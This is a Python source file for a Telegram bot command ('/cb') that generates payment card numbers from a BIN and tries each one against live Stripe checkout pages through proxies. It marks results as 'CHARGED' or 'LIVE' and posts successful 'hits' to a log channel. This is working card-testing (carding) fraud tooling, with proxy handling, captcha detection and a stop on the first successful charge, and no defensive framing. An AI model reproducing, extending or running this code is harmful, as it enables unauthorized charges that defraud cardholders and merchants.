import re, time, html, io
from telethon import events
import config, utils, database as db
from utils import sbold, premium_emoji, format_hit_log, send_hit_log
from Api.stripe import AsyncStripeChecker, generate_card

STATUS_LABELS = {
    "CHARGED": "𝐂𝐡𝐚𝐫𝐠𝐞𝐝 💎", "LIVE": "𝐋𝐢𝐯𝐞 ✅", "3DS": "𝟑𝐃𝐒",
    "HCAPTCHA": "𝐇𝐜𝐚𝐩𝐭𝐜𝐡𝐚", "DECLINED": "𝐃𝐞𝐜𝐥𝐢𝐧𝐞𝐝", "ERROR": "𝐄𝐫𝐫𝐨𝐫"
}

def format_msg(raw):
    if " - " in raw:
        c, d = raw.split(" - ", 1)
        return f"{c.lower()} - {d.capitalize()}"
    if ": " in raw:
        c, d = raw.split(": ", 1)
        return f"{c.lower()}: {d.capitalize()}"
    return raw.capitalize()

def register(client):
    @client.on(events.NewMessage(pattern=r'^/cb(\s|$|@)'))
    async def cb_command(event):
        if not utils.is_authorized(event):
            return
        uid = event.sender_id
        if not utils.is_admin(uid):
            await event.reply("𝗬𝗼𝘂 𝗱𝗼𝗻𝘁 𝗵𝗮𝘃𝗲 𝗽𝗲𝗿𝗺𝗶𝘀𝘀𝗶𝗼𝗻 𝘁𝗼 𝘂𝘀𝗲 𝘁𝗵𝗶𝘀 𝗰𝗼𝗺𝗺𝗮𝗻𝗱!!")
            return

        _, proxy_raw = utils.get_proxy_dict()
        if not proxy_raw:
            await event.reply("╰ 𝗣𝗹𝗲𝗮𝘀𝗲 𝗳𝗶𝗿𝘀𝘁 𝗮𝗱𝗱 𝘆𝗼𝘂𝗿 𝗽𝗿𝗼𝘅𝘆")
            return

        args = event.text.split(maxsplit=3)
        if len(args) < 3:
            await event.reply("/cb <url> <bin> [count]\n\nGenerate & check cards from a BIN.")
            return

        url = args[1]
        if not any(x in url for x in ["checkout.stripe.com", "buy.stripe.com", "cs_live"]):
            await event.reply((
                "𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝗨𝗥𝗟\n"
                "━━━━━━━━━━━━━━\n"
                "𝗧𝗵𝗲 𝗨𝗥𝗟 𝘆𝗼𝘂 𝗲𝗻𝘁𝗲𝗿𝗲𝗱 𝗶𝘀 𝗻𝗼𝘁 𝘀𝘂𝗽𝗽𝗼𝗿𝘁𝗲𝗱.\n"
                "𝗢𝗻𝗹𝘆 𝗦𝘁𝗿𝗶𝗽𝗲 𝗰𝗵𝗲𝗰𝗸𝗼𝘂𝘁 𝗹𝗶𝗻𝗸𝘀 𝗮𝗿𝗲 𝗮𝗹𝗹𝗼𝘄𝗲𝗱.\n"
                "━━━━━━━━━━━━━━\n"
                "𝗨𝗥𝗟 𝗺𝘂𝘀𝘁 𝗰𝗼𝗻𝘁𝗮𝗶𝗻:\n"
                "checkout.stripe.com\n"
                "buy.stripe.com\n"
                "cs_live\n"
                "━━━━━━━━━━━━━━"
            ))
            return

        bin_code = args[2].strip()
        count = 10
        if len(args) > 3:
            try:
                count = int(args[3])
                if count < 1: count = 1
                if count > 20: count = 20
            except:
                pass

        status_msg = await event.reply(
            f"{sbold('RIP')}\n"
            f"━━━━━━━━━━━━━━\n"
            f"𝗙𝗲𝘁𝗰𝗵𝗶𝗻𝗴 𝗰𝗵𝗲𝗰𝗸𝗼𝘂𝘁 𝗱𝗲𝘁𝗮𝗶𝗹𝘀...\n"
            f"━━━━━━━━━━━━━━",
            parse_mode='html'
        )

        cards = [generate_card(bin_code) for _ in range(count)]
        t0 = time.time()

        checker = AsyncStripeChecker(url, proxy_raw)
        try:
            await checker.init_session()
            if not await checker.prefetch():
                await client.edit_message(event.chat_id, status_msg.id,
                    "[✗] 𝗙𝗮𝗶𝗹𝗲𝗱 𝘁𝗼 𝗲𝘅𝘁𝗿𝗮𝗰𝘁 𝗰𝗵𝗲𝗰𝗸𝗼𝘂𝘁 𝗱𝗲𝘁𝗮𝗶𝗹𝘀.", parse_mode='html')
                return

            def get_header(has_charged):
                m = html.escape(checker.merchant)
                h = (
                    f"{sbold('RIP')}\n"
                    f"━━━━━━━━━━━━━━\n"
                    f"𝗦𝗶𝘁𝗲: {m}\n"
                )
                if has_charged and checker.success_url and checker.success_url != "N/A":
                    h += f"𝗦𝘂𝗰𝗰𝗲𝘀𝘀 𝗨𝗿𝗹: <a href='{checker.success_url}'>Click Here</a>\n"
                h += (
                    f"𝗔𝗺𝗼𝘂𝗻𝘁: {checker.amount_str}\n"
                    f"𝗖𝗮𝗿𝗱𝘀: {count}\n"
                    f"━━━━━━━━━━━━━━\n"
                )
                return h

            has_charged = False
            card_results = ""

            try:
                await client.edit_message(event.chat_id, status_msg.id,
                    get_header(False) + "𝗛𝗶𝘁𝘁𝗶𝗻𝗴 𝗶𝗻 𝗽𝗿𝗼𝗴𝗿𝗲𝘀𝘀...",
                    parse_mode='html', link_preview=False)
            except:
                pass

            for idx, c in enumerate(cards, 1):
                start_t = time.time()
                res = await checker.charge_card(c)
                elapsed = round(time.time() - start_t, 2)

                if res["status"] == "HCAPTCHA":
                    res["message"] = "Captcha Detected"

                st = res.get("status", "ERROR")
                label = STATUS_LABELS.get(st, "𝐄𝐫𝐫𝐨𝐫")
                msg_raw = res.get("message", "")
                fmsg = format_msg(msg_raw)
                msg_safe = html.escape(fmsg)

                if st == "CHARGED":
                    has_charged = True

                card_results += (
                    f"𝗖𝗮𝗿𝗱 #{idx}:\n"
                    f"<code>{html.escape(c['full'])}</code>\n"
                    f"𝗦𝘁𝗮𝘁𝘂𝘀: {label}\n"
                    f"𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲: {msg_safe}\n"
                    f"𝗧𝗶𝗺𝗲: {elapsed}s\n"
                    f"━━━━━━━━━━━━━━\n"
                )

                full = get_header(has_charged) + card_results
                if len(full) < 4000:
                    try:
                        await client.edit_message(event.chat_id, status_msg.id, full,
                            parse_mode='html', link_preview=False)
                    except:
                        pass

                if st in ("CHARGED", "LIVE"):
                    tag = "💎" if st == "CHARGED" else "✅"
                    label2 = "CHARGED" if st == "CHARGED" else "LIVE"
                    log_text = format_hit_log(checker.merchant, msg_raw, checker.amount_str,
                        f"<a href=\"tg://user?id={uid}\">{html.escape(sbold(event.sender.first_name or ''))}</a> [𝗔𝗗𝗠𝗜𝗡]", tag, label2)
                    await send_hit_log(client, log_text)
                    if st == "CHARGED":
                        break

            final_footer = f"[✓] 𝗔𝗹𝗹 𝗰𝗮𝗿𝗱𝘀 𝗽𝗿𝗼𝗰𝗲𝘀𝘀𝗲𝗱 𝘀𝘂𝗰𝗰𝗲𝘀𝘀𝗳𝘂𝗹𝗹𝘆\n𝗥𝗲𝗾 𝗕𝘆: <a href=\"tg://user?id={uid}\">{html.escape(sbold(event.sender.first_name or ''))}</a>"
            final_text = get_header(has_charged) + card_results + final_footer
            if len(final_text) < 4000:
                try:
                    await client.edit_message(event.chat_id, status_msg.id, final_text,
                        parse_mode='html', link_preview=False)
                except:
                    pass
            else:
                file_bio = io.BytesIO(card_results.encode('utf-8'))
                file_bio.name = "CB_Results.txt"
                try:
                    await client.send_file(event.chat_id, file_bio,
                        caption=get_header(has_charged) + final_footer, parse_mode='html')
                except:
                    pass
        finally:
            await checker.close()
            utils.release_proxy(proxy_raw)
